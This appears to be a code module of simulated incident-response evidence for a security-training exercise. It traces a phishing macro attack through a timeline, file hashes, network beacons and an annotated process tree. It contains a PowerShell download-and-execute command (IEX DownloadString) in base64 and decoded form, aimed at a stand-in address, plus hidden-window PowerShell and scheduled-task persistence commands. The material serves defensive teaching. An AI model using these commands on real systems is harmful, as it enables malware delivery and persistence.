// SIMULATED evidence for incident IRS-2026-0142. Not from any real system.
// The address is written "hxxp" (defanged) so nobody can click it by accident.
export const ENCODED = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAeAB4AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA0ADUALwB1AHAAZABhAHQAZQAuAHAAcwAxACcAKQA='
export const DECODED = "IEX (New-Object Net.WebClient).DownloadString('hxxp://203.0.113.45/update.ps1')"
export const hashes = [
  { file: 'Invoice_Q4.docm', sha256: '8118222538a02be2f7a3ed4adbdd122324d6fe947600b605c68a8acd5e227f24', verdict: 'Malicious (simulated)', note: 'Email attachment containing the macro' },
  { file: 'update.ps1', sha256: '7919c8401929242d013fd9f2f9356e081344fb72e6645b844309cf01860bd519', verdict: 'Malicious (simulated)', note: 'Downloaded script' },
  { file: 'powershell.exe', sha256: '2dd86bd6d32098495693bfa4120f9b6c9709ba47d7a3bae979754246499903a1', verdict: 'Legitimate Windows file (simulated hash)', note: 'A real tool that was misused' },
]

export const timeline = [
  { time: '10:11', title: 'Phishing email delivered', detail: 'From accounts@vendor-billing.example with Invoice_Q4.docm', level: 'medium' },
  { time: '10:12', title: 'Document opened', detail: 'Rahul opened the attachment and enabled content', level: 'medium' },
  { time: '10:14:02', title: 'Word started PowerShell', detail: 'Hidden window, encoded command', level: 'high' },
  { time: '10:14:05', title: 'Script downloaded', detail: 'Connection to 203.0.113.45:80', level: 'high' },
  { time: '10:14:31', title: 'Scheduled task created', detail: 'OfficeUpdateCheck runs update.ps1 at sign-in', level: 'high' },
  { time: '10:15:10', title: 'First beacon', detail: '2 KB sent to 203.0.113.45:443', level: 'high' },
  { time: '10:16', title: 'Wazuh alert raised', detail: 'Rule 100201, level 12', level: 'info' },
  { time: '10:31', title: 'Endpoint isolated', detail: 'Scripted isolation time for this exercise', level: 'good' },
]

export const network = [
  { time: '10:14:05', src: '10.20.4.15:51532', dst: '203.0.113.45:80', proto: 'HTTP', kb: 18, dir: 'Inbound download', note: 'update.ps1' },
  { time: '10:15:10', src: '10.20.4.15:51540', dst: '203.0.113.45:443', proto: 'TCP', kb: 2, dir: 'Outbound', note: 'Beacon with host details' },
  { time: '10:20:10', src: '10.20.4.15:51588', dst: '203.0.113.45:443', proto: 'TCP', kb: 0.4, dir: 'Outbound', note: 'Beacon' },
  { time: '10:25:10', src: '10.20.4.15:51621', dst: '203.0.113.45:443', proto: 'TCP', kb: 0.4, dir: 'Outbound', note: 'Beacon' },
  { time: '10:30:10', src: '10.20.4.15:51655', dst: '203.0.113.45:443', proto: 'TCP', kb: 0.4, dir: 'Outbound', note: 'Beacon' },
]

export const processTree = [
  { id: 'outlook', name: 'OUTLOOK.EXE', pid: 4120, ppid: 3988, depth: 0, bad: false, cmd: 'OUTLOOK.EXE', explain: 'The mail program. Normal by itself; the attachment arrived here.' },
  { id: 'word', name: 'WINWORD.EXE', pid: 6244, ppid: 4120, depth: 1, bad: false, cmd: 'WINWORD.EXE /n "C:\\Users\\rahul\\Downloads\\Invoice_Q4.docm"', explain: 'Word opened the attachment. Opening a document is normal. What it does next is not.' },
  { id: 'ps', name: 'powershell.exe', pid: 7788, ppid: 6244, depth: 2, bad: true, cmd: 'powershell.exe -NoP -W Hidden -Enc ' + ENCODED.slice(0, 44) + '…', explain: 'Word has no normal reason to start PowerShell. The window is hidden and the command is encoded.' },
  { id: 'sch', name: 'schtasks.exe', pid: 8012, ppid: 7788, depth: 3, bad: true, cmd: 'schtasks /create /tn OfficeUpdateCheck /sc onlogon /tr "powershell -File %APPDATA%\\update.ps1"', explain: 'Creates persistence: the script will run again every time Rahul signs in.' },
]
